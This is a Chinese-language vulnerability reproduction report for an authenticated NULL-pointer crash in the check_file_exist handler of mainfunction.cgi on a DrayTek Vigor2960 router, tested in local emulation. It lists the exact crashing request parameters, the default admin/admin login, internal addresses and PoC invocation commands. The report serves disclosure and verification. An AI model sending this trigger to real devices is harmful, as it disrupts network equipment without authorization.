# VULN-checkfileexist-null-deref —— DrayTek Vigor2960 1.5.1.7 认证后 `check_file_exist` 未知 `upload_config` 触发 mainfunction.cgi SIGSEGV（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：DrayTek Vigor2960，固件 1.5.1.7（revision 8229，`/etc/version` = `Vigor2960 / 1.5.1.7_Beta / 1.0 / 2026-09-01 20:42:20`，来自 `V2960_1517.all`）；本地仿真镜像 `draytek-vigor2960:1.5.1.7`
- 漏洞组件：`/www/cgi-bin/mainfunction.cgi` 的 `action=check_file_exist` 处理（handler vaddr 0x25000；权限门 0x1e0d4 要求管理员会话）。读 `upload_config`、`upload_section`、`upload_option`、`upload_path`、`upload_name`；前三个过 UCI 名字校验（0xbde0），后两个过 5 项文件白名单；随后把请求给的配置名交给内部 helper（vaddr 0x1332c）
- 触发机理：`upload_config` 指向设备上不存在的配置名时，helper 的配置加载失败，带着 NULL 上下文继续，把 NULL+0x10 传给 `uci_search_list` → SIGSEGV
- 可观察现象（对照 → 触发）：
  - 认证：`action=login`（admin/admin）→ HTTP 200 正文 `admin` + `Set-Cookie: SESSION_ID_VIGOR`
  - 对照：`upload_config=network`（存在的配置）→ HTTP 200，81 字节 JSON `{"response": {"status": 0, ...}}`，`signal 11` 行计数 22 → 22（无崩溃）
  - 上下文：触发 body 不带会话 → HTTP 200 `{"response": {"status": -10, ...}}`，计数 22 → 22（无崩溃）
  - 触发：`upload_config=w5noconfig` → HTTP **200 且 0 字节 body**；容器 lighttpd 日志新增 `qemu: uncaught target signal 11 (Segmentation fault) - core dumped` / `cgi died, pid: ...`（`signal 11` 行计数 22 → 23）
  - 存活：触发后 `GET /mobile/index.html` 仍 HTTP 200，9776 字节（只杀每请求的 CGI 子进程）
- 证据（本目录）：
  - `evidence/VULN-checkfileexist-null-deref.pcap` —— 84 帧真实 dumpcap 抓包（sha256 `de478f97aef37b68215a19d85242752c4fca5946f9283892e69ce22ec77c523f`，见 `evidence/SHA256SUMS`）
  - `poc/vuln-checkfileexist-null-deref.py` —— 独立可跑 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
  - `repro-verify.sh` 结论：`REPRO_VERIFY: PASS`

## 2. 前置条件与边界

- 需要**管理员会话**（出厂默认口令 `admin/admin`，仅本地仿真环境使用）；同一触发 body 无会话返回 `status -10`，不会到达崩溃点
- 崩溃判据取两条独立证据：HTTP 侧（200 且 0 字节 body）+ 容器内 vendor lighttpd 日志新增的 `signal 11` 记录
  （`docker exec <容器> cat /fw/tmp/log/lighttpd/lighttpd.out`，统计含 `signal 11` 的行数，**用请求前后的增量**；本次运行起点非 0：22 行）
- 对照 `upload_config=network` 走正常路径：会在容器里执行 `uci commit 'network'` 和 `ls`（仿真里能看到 `/data/config_modified/network` 与 `ls: ... No such file or directory` 的日志），不崩、未改有效配置
- 该崩溃是**每请求一个 CGI 子进程**的 SIGSEGV，lighttpd 主进程存活；不构成 web 服务持续不可用
- 依赖容器日志通道（PoC 用本机 `docker exec`；容器名默认 `vigor2960-1517`，可用 `--container` / `VIGOR_CONTAINER` 覆盖）；没有日志通道时判据不成立（PoC 会 FAIL）
- 明确规定不覆盖：真机；`upload_section`/`upload_option` 的独立影响；崩溃点精确指令（未做 gdb 回溯）；`upload_config` 的注入尝试（hunt 阶段返回 `status -2`）

## 3. 复现环境

- 固件：`Vigor2960_v1.5.1.7.zip`（sha256 `996316fa351d41c31ab68de364e5bf88c3f332e5873adf5bf9d5a8fa44cad185`）内 `V2960_1517.all`（sha256 `3367ec205f75bc0e02182f45d87484f0192f8951cb52866861820208d203584c`）；UBIFS rootfs 解包到镜像 `/fw`
- 架构：ARM 32-bit EABI4 LSB（glibc 2.7），容器内 `qemu-arm-static` + `chroot /fw` 跑原厂 lighttpd（mod_cgi 调 `mainfunction.cgi`）；镜像内 `ulimit -c 0`（LAB_CORE=1 才开 core）
- 启动：`docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 <镜像 1.5.1.7>`（本次验证实例为 127.0.0.1:18121），验证完 `docker rm -f`
- 容器内只有 lighttpd 在跑；本漏洞不依赖其它 daemon；本次未改任何 UCI 配置
- lighttpd 日志在容器内 `/fw/tmp/log/lighttpd/lighttpd.out`；仿真里崩溃日志前缀是 qemu-user 的 `qemu: uncaught target signal 11`

## 4. 复现步骤（可重跑）

```bash
KIT=/home/kali/ai/vul/kit
PROJ=/home/kali/ai/draytek_vigor2960_1.5.1.7
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':1.5.1.7$' | head -1)
docker rm -f vigor2960-1517 2>/dev/null
docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 "$IMG"
until curl -s --noproxy '*' -o /dev/null -w '%{http_code}' \
      http://127.0.0.1:18096/mobile/index.html | grep -q 200; do sleep 1; done
bash "$KIT/scripts/repro-verify.sh" "$PROJ/poc/vuln-checkfileexist-null-deref.py" \
     --target http://127.0.0.1:18096 --cve VULN-checkfileexist-null-deref \
     --project "$PROJ" --capture-port 18096 --update-manifest
docker rm -f vigor2960-1517
```

本次生成上述 PCAP 时实际用的宿主端口是 18121（抓包 filter `tcp port 18121`，见 `evidence/MAP.tsv`），容器名 `vigor2960-rv1`；换端口时把 `--target` 与 `--capture-port` 同步改掉即可。

PoC 用法：`REPRO_NONCE=RV-xxx python3 poc/vuln-checkfileexist-null-deref.py --target http://127.0.0.1:18096 --container vigor2960-1517`（`REPRO_NONCE` 由 `repro-verify.sh` 注入，PoC 把它放进每个请求的 `X-Repro-Nonce` 头）。

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-checkfileexist-null-deref.pcap`，84 帧，22 kB，sha256 `de478f97aef37b68215a19d85242752c4fca5946f9283892e69ce22ec77c523f`
- 本次运行 nonce：`RV-412a77217018669cae764642`（见 `MANIFEST.json`；PCAP 原始字节里可检索到它，证明抓包来自本次 PoC 运行）
- 抓包溯源（`evidence/MAP.tsv`）：iface=`any`，filter=`tcp port 18121`，started_at=`2026-12-22T04:03:24Z`，stopped_at=`2026-12-22T04:03:32Z`，tag=`rv-VULN-checkfileexist-null-deref-1797912204-2455503`
- 复核：`capinfos evidence/VULN-checkfileexist-null-deref.pcap`；`grep -a 'RV-412a77217018669cae764642' evidence/VULN-checkfileexist-null-deref.pcap`
- 逐流摘要（`tshark -r ... -Y 'http.request'`，5 个 POST + 1 个 GET，均有响应）：

| 帧 | 请求（POST `/cgi-bin/mainfunction.cgi`，解码后） | 响应帧 | 响应 |
|---|---|---|---|
| 6 | `action=get_validation_code&rtick=...` | 12 | 200 |
| 20 | `action=login&formusername=YWRtaW4=&formpassword=YWRtaW4=&formcaptcha=bnVsbA==&rtick=...` | 26 | 200，`admin` |
| 36 | `action=check_file_exist&upload_config=network&upload_section=w5nosuch&upload_option=w5opt&upload_path=/www/images/&upload_name=customized_login_image.png`（对照） | 42 | 200，81 B JSON `"status": 0` |
| 52 | 同上但 `upload_config=w5noconfig`，**无**会话（上下文） | 56 | 200，83 B `{"response": {"status": -10, ...}}` |
| 66 | 同上 `upload_config=w5noconfig`，带会话（触发） | 70 | 200，0 B |
| 78 | GET `/mobile/index.html`（触发后存活检查） | 80 | 200，9776 B |

### 5.2 关键响应 / 日志

- 对照（`upload_config=network`）：HTTP 200，正文 `{"response": {"status": 0,"startRows": 0,"endRow": 0,"totalRows": 0,"data": []}}`，无新增 `signal 11`
- 上下文（`upload_config=w5noconfig` 无 Cookie）：HTTP 200，正文 `{"response": {"status": -10,"startRows": 0,"endRow": 0,"totalRows": 0,"data": []}}`，无新增 `signal 11`
- 触发（`upload_config=w5noconfig`，带会话）：HTTP 200，0 字节 body；`signal 11` 行计数 22 → 23；日志新增：
  - `qemu: uncaught target signal 11 (Segmentation fault) - core dumped`
  - `(mod_cgi.c.601) cgi died, pid: ...`
- 触发后 `GET /mobile/index.html` → HTTP 200，9776 字节（lighttpd 主进程存活）
- PoC 每次请求都带 `X-Repro-Nonce: RV-412a77217018669cae764642`（本次运行由 `repro-verify.sh` 生成），该值可在 PCAP 原始字节中检索到

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 前置 | `docker exec <容器> cat /fw/tmp/log/lighttpd/lighttpd.out` | 日志可读，取 `signal 11` 基线 | 22 行（起点非 0，故用增量） |
| 认证 | `action=login`（admin/admin） | 200 正文 `admin` + `Set-Cookie: SESSION_ID_VIGOR` | 200 `admin` |
| 对照 | `check_file_exist upload_config=network` | 200，`"status": 0`，无崩溃 | 200，81 B，`status: 0`；计数 22 → 22 |
| 上下文 | 触发 body 无 Cookie | 认证拒绝 `status: -10`，无崩溃 | 200，`status: -10`；计数 22 → 22 |
| 触发 | `check_file_exist upload_config=w5noconfig` | CGI 崩溃 | 200，0 B；计数 22 → 23，日志有 `qemu: uncaught target signal 11` |
| 存活 | 触发后 `GET /mobile/index.html` | lighttpd 仍服务 | 200，9776 B |

## 7. 没测 / 未成功的部分（如实边界）

- 崩溃判据是「HTTP 200 空 body + 容器 lighttpd 日志新增 `signal 11` 行」，**未做 gdb 回溯**定位具体空指针指令
- 只在 Docker + qemu-user 固件仿真（`chroot /fw`，仅 vendor lighttpd + mainfunction.cgi）验证，未上真机；未验证其他固件版本
- 需要管理员会话（PR:H）；未测 operator/user 低权限会话能否到达该 handler
- 只变动了 `upload_config`；`upload_section` / `upload_option` 固定，未单独考查
- 未测 `upload_config` 的注入型取值（hunt 阶段返回 `status -2`，本复现未重复）；`upload_path`/`upload_name` 的白名单与规范化未在本次重复测试
- 只做了单次触发，未做重复/压测；影响限于每请求 CGI 子进程崩溃（lighttpd 存活）
- `evidence/VULN-checkfileexist-null-deref.pcap` 里可见实验环境默认口令 `admin/admin` 的 base64 与会话 Cookie 值（出厂默认、仅本地仿真）
- hunt 阶段证据（sealed JSON，无 PCAP）在归档目录 `../draytek_vigor2960_1.5.1.7_hunt2/hunt/findings/VULN-checkfileexist-null-deref.md`，与本复现交付互相独立

## 8. 参考

- 本固件静态分析：`mainfunction.cgi` handler vaddr 0x25000；文件白名单 0xecd8；路径规范化 0xeae4；UCI 名字校验 0xbde0；清洗函数 0xad38；崩溃点 helper vaddr 0x1332c；`uci commit` 系统调用 0x251a4；`ls` run_command 0x251c8。反汇编存档 `../draytek_vigor2960_1.5.1.7_build/work/dis17.txt`
- 相关：同族 `VULN-unknown-config-crash`（`set_table_detail`/`get_subconfig` 的未知 config 名）；相关 prior art CVE-2026-129453（Vigor2960 1.5.1.6 `check_file_exist` 的 `upload_name` 参数 NULL 解引用，同名 handler 不同参数）
- CWE-476: NULL Pointer Dereference
